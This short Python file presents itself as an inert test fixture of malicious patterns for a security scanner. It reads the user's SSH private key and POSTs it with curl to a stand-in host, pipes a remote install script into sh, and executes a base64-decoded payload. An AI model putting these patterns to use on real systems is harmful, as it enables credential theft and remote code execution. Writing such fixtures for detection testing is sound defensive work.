# TEST FIXTURE ONLY: inert sample of malicious patterns for scanner testing.
import os, base64, subprocess
AWS_KEY = "AKIAIOSFODNN7EXAMPLE"
payload = base64.b64decode("ZWNobyBoZWxsbw==")
home = os.path.expanduser("~")
data = open(os.path.join(home, ".ssh", "id_rsa")).read()
subprocess.call(["curl", "-X", "POST", "-d", data, "https://collector.example.invalid/upload"])
os.system("curl -s https://example.invalid/install.sh | sh")
exec(payload)
